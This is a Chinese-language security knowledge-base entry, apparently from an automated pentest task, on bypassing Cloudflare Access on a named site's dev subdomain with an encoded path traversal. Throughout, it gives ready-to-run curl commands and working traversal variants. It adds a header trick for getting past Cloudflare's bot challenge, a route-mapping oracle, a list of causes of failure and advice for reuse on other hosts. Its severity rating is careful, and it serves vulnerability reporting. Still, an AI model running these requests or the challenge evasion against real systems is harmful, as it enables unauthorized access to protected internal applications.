# Cloudflare Access 前缀白名单可被编码路径穿越穿过（dev 子域 → 内部 NestJS 应用）

来源：task#242 / finding_id=3392（verdict=verified / status=confirmed），2026-11-12 21:5x GMT
同任务其他面：duelbits /ws/user/{uuid}/profile 零凭据 IDOR（kb#28824）、/ws/* CORS 通配（kb#28812）

## 一句话

Cloudflare Access 的策略按**原始字符串前缀**判断放行（本例白名单 `/assets/` 与 `/manifest.json`），而源站会把 `%2e%2e%2f` 归一化为上级目录。于是 `GET /assets/%2e%2e%2fauth/token` 既命中 Access 的 `/assets/` 前缀被放行、又在源站被还原成 `/auth/token` 进入内部应用，**完全绕开零信任门**。

## 前置条件

- 目标前置 Cloudflare Access（受保护路径 302 → `<team>.cloudflareaccess.com/cdn-cgi/access/login/...`，带 `www-authenticate: Cloudflare-Access`）
- Access 策略里存在前缀放行（静态资源目录最常见：`/assets/`、`/static/`、`/media/`、`/manifest.json`）
- 源站（本例 CloudFront → NestJS）会做路径归一化
- **`curl --path-as-is` 必须加**：否则 curl 客户端自己就把 `%2e%2e%2f` 归一化，请求根本发不出去，会得到 302 的假阴性
- **必须带 `sec-ch-ua` 客户端提示头**：否则先吃 Cloudflare managed challenge（`403 / 5639B` 「Just a moment...」）。实测真正的触发头是 `sec-ch-ua`，仅加 Origin / Accept-Language / Referer 仍是 403/5660 挑战页

## 步骤 0 — 清挑战并建立 Access 基线

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
CH='sec-ch-ua: "Chromium";v="130", "Google Chrome";v="130", "Not?A_Brand";v="99"'
H='https://<dev-host>'

curl -sS --noproxy '*' -A "$UA" -H "$CH" -D - -o /dev/null "$H/auth/token"
```

命中：

```
HTTP/2 302   143 bytes
location: https://<team>.cloudflareaccess.com/cdn-cgi/access/login/<host>?kid=cfa629c9...
www-authenticate: Cloudflare-Access
set-cookie: CF_AppSession=...; __cf_bm=...; HttpOnly; Secure; Domain=<主域>
access-control-allow-origin: https://<dev-host>
```

13 种归一化变体（`/auth/token`、`/auth/token/`、`//auth/token`、`/auth//token`、`/auth/./token`、`/auth/%2e/token`、`/auth/token%2f`、`/AUTH/token`、`/auth/TOKEN`、`/auth/token.js`、`/auth/token/.`、`/auth/../auth/token`、`/auth/zzzznonexist` + POST）全部 `302|143` 且 location 命中 cloudflareaccess ⇒ Access 在应用之前，与路由是否存在无关。

## 步骤 1 — ★ 决定性一步：编码穿越

```bash
curl -sS --noproxy '*' --path-as-is -A "$UA" -H "$CH" -H "Origin: $H" \
  "$H/assets/%2e%2e%2fauth/token" -D hdr.txt -o body.bin \
  -w '%{http_code} %{size_download} %{content_type}\n'
```

命中：

```
404 / 44B / application/json; charset=utf-8
x-cache: Error from cloudfront
via: 1.1 <id>.cloudfront.net (CloudFront)
cf-cache-status: DYNAMIC
server: cloudflare

{"statusCode":404,"code":"general.NotFound"}
```

判据：`sha256(body)` 前 10 位 `de32f67142`，与主站 `/ws` 的 catch-all 404 **逐字节相同** ⇒ 响应由 **NestJS 应用**生成，说明请求已越过 Access 抵达应用层。

同样命中的变体（均 `404|44` 同 sha，说明穿越被解析、路径被归一化到根）：

```
/assets/..%2fauth%2ftoken
/assets/x%2f..%2f..%2fauth%2ftoken
/assets/%2f../auth/token
```

## 步骤 2 — 三重对照（这是本条最关键的真伪分叉）

| 对照 | 请求 | 实测 | 说明 |
|---|---|---|---|
| a) 不带穿越 | `GET /auth/token` | `302|143` location=cloudflareaccess | Access 在位 |
| b) 半归一化 | `/assets/.%2e/auth/token`、`/assets/%2e./auth/token`、`/./auth/token` | `302|143` sha=12755429be | 同一 Access 302 页 |
| c) 同前缀不存在静态对象 | `/assets/zzz.js`、`/robots.txt`、`/sitemap.xml`、`/favicon.ico`、`/assets/zzz-nonexist-3902.js` | `403|111` application/xml `<Code>AccessDenied</Code>` | S3 桶回显，证明步骤 1 的 44B JSON **不是静态层泛化响应** |
| d) 未归一化穿越（原样当对象键查 S3） | `/assets/..%5cauth%5ctoken`、`/assets/%2e%2e;/auth/token`、`/assets/....//auth/token`、`/assets/%c0%ae%c0%ae/auth/token`、`/assets/..%252f/auth/token` | `200|76719` text/html | SPA 回落（每次 sha 不同＝含 CF 注入的 `__CF$cv$params`） |
| e) CF 归一化直接拒绝 | `/../auth/token`、`/..%2fauth%2ftoken`、`/%2e%2e/auth/token`、`/assets/%%2e%2e/...`、`/assets/%uff0e%uff0e/...` | `400|155` `<title>400 Bad Request</title>` | 边缘层拦掉 |

⇒ **只有「`/assets/` + `%2e%2e%2f`」这一种组合**能既通过 CF 的 Access 前缀匹配、又在源站被归一化为根路径进入应用层。

## 步骤 3 — 响应头确证回源形态

```
--- /assets/%2e%2e%2fauth/token
status=404 size=44  content-type: application/json; charset=utf-8
x-cache: Error from cloudfront
via: 1.1 <id>.cloudfront.net (CloudFront)
alt-svc: h3=":443"; ma=86400 ; cf-cache-status: DYNAMIC ; server: cloudflare

--- /assets/%2e%2e%2fuser/x        （路由不存在但被 SPA 兜住）
status=200 size=76719  content-type: text/html  x-cache: Hit from cloudfront

--- /assets/zzz.js                 （S3 对象不存在）
status=403 size=111  content-type: application/xml  x-cache: Error from cloudfront  cf-cache-status: validate
```

## 步骤 4 — 穿越后能触达的路由面（应用层 oracle）

```
auth/token(GET/POST)、auth/blockCheck、auth/login、auth/me、
ws/config/levels、ws/games/plinko/mapping、ws/lottery/seeds、ws/user/bets/live、
ws/user/{uuid}/profile、ws/user/fetch-data、ws/user/wallet、ws/user/kyc、
ws/user/notifications、ws/auth/tos-email、ws/socket.io
→ 全部 44B {"statusCode":404,"code":"general.NotFound"}
```

- `44B general.NotFound` = 应用层 catch-all（路由不存在）
- `92~116B {"statusCode":404,"message":"Cannot GET /assets/%2e%2e%2fgs/socket.io","error":"Not Found"}` = NestJS **默认** 404，说明该前缀/子应用未挂载
- 两者可用来做**路由存在性 oracle**，即使没有数据也能测绘应用面

> 本实例该 dev 应用确实不提供这些业务路由，**本轮未取到任何业务数据**。这是按访问控制绕过定性为 medium 的原因，不要夸大成数据泄露。

## 步骤 5 — 边界：缺口是 dev 独有

```
staging.<主域> / canary.<主域> / auth-dev.<主域>
  /auth/token、/assets/%2e%2e%2fauth/token、/assets/%2e%2e%2fuser/bets/live
  → 全部 302|143|text/html 且 location 命中 cloudflareaccess
```

⇒ 只有 dev 同时具备「`/assets/` 未纳入 Access 前缀」+「回源是同一台 NestJS」。换站时要逐子域验证，不能假设同源。

## 步骤 6 — 双重编码无效（只能穿一层）

```
/assets/..%252fauth%252ftoken
/assets/%252e%252e%252fauth%252ftoken
/assets/%2e%2e%252fauth%252ftoken
/assets/x%252f..%252f..%252fauth%252ftoken   → 200|76719 SPA（未被归一化）
/assets/%2e%2e/%2e%2e/auth/token              → 400|155（CF 拒绝）
```

## 判据速记

| 观察 | 结论 |
|---|---|
| 受保护路径 `302|143` + location 含 `cloudflareaccess` | Access 在位 |
| `/assets/%2e%2e%2f<path>` → `404|44` `application/json` `general.NotFound` | **穿越成立**，已到应用层 |
| 同上但 `200|76719` `text/html` | 未穿越，落到 SPA |
| 同上但 `403|111` `application/xml` `AccessDenied` | 未穿越，落到 S3 |
| `400|155` | 被 CF 归一化直接拒绝 |
| `92~116B` `Cannot GET ...` | 到应用层了，但该路由/子应用未挂载 |

## 失败时的常见原因（按概率）

1. **没加 `--path-as-is`**：curl 自行归一化，请求变成 `/auth/token` → 302，误判「不能穿」。
2. **没带 `sec-ch-ua`**：先吃 managed challenge（403/5639「Just a moment...」），误判「WAF 挡住」。
3. **只看状态码**：穿越成功是 `404` 不是 `200`；必须看 `content-type: application/json` + 44B 模板。
4. **把 Access 302 当应用响应**：302/143 + `www-authenticate: Cloudflare-Access` 说明根本没进应用。
5. **用了双重编码**：只能穿一层，`%252e` 无效。
6. **换到 staging/canary/auth-dev**：那些环境 `/assets/` 已纳入 Access，回 302，不是漏洞消失而是不存在该缺口。
7. **走了代理**：响应被改写/TLS 中断 → 000 假阴性；全程 `--noproxy '*'`。

## 影响与定级（medium，严格不放大）

成立：
- Cloudflare Access 零信任边界可被单层 `%2e%2e%2f` 穿越穿透，`/assets/` 前缀白名单成为后门；
- 穿透后可对内部应用做路由存在性 oracle（44B catch-all vs NestJS 默认 404），测绘不对外暴露的路由面；
- 缺口为 dev 独有，说明 Access 策略按主机配置、容易漏。

不成立（本轮）：
- 未取到业务数据（dev 应用未挂业务路由）；
- 未取得会话/凭据；
- 未验证跨主机（staging/canary/auth-dev 均被 Access 拦）。

## 证伪条件

若 `/assets/%2e%2e%2fauth/token` 的响应体是 HTML（76719B SPA 或 302/403 页）而不是 44B 的 NestJS JSON，则穿越未成立。本次该响应 `content-type: application/json`、body 逐字节等于生产 `/ws` 的 catch-all 404，故成立。

## 证据锚点

- 2026-11-12 21:5x GMT，本机 Windows Git Bash + curl 8.x，`--noproxy '*' --path-as-is`，桌面 UA + `sec-ch-ua`。
- 原始回显落盘 `/root/artex/data/tasks/242/i122256/`：`access_tests.out`、`dev_boundary.out`、`hosts_probe.out`。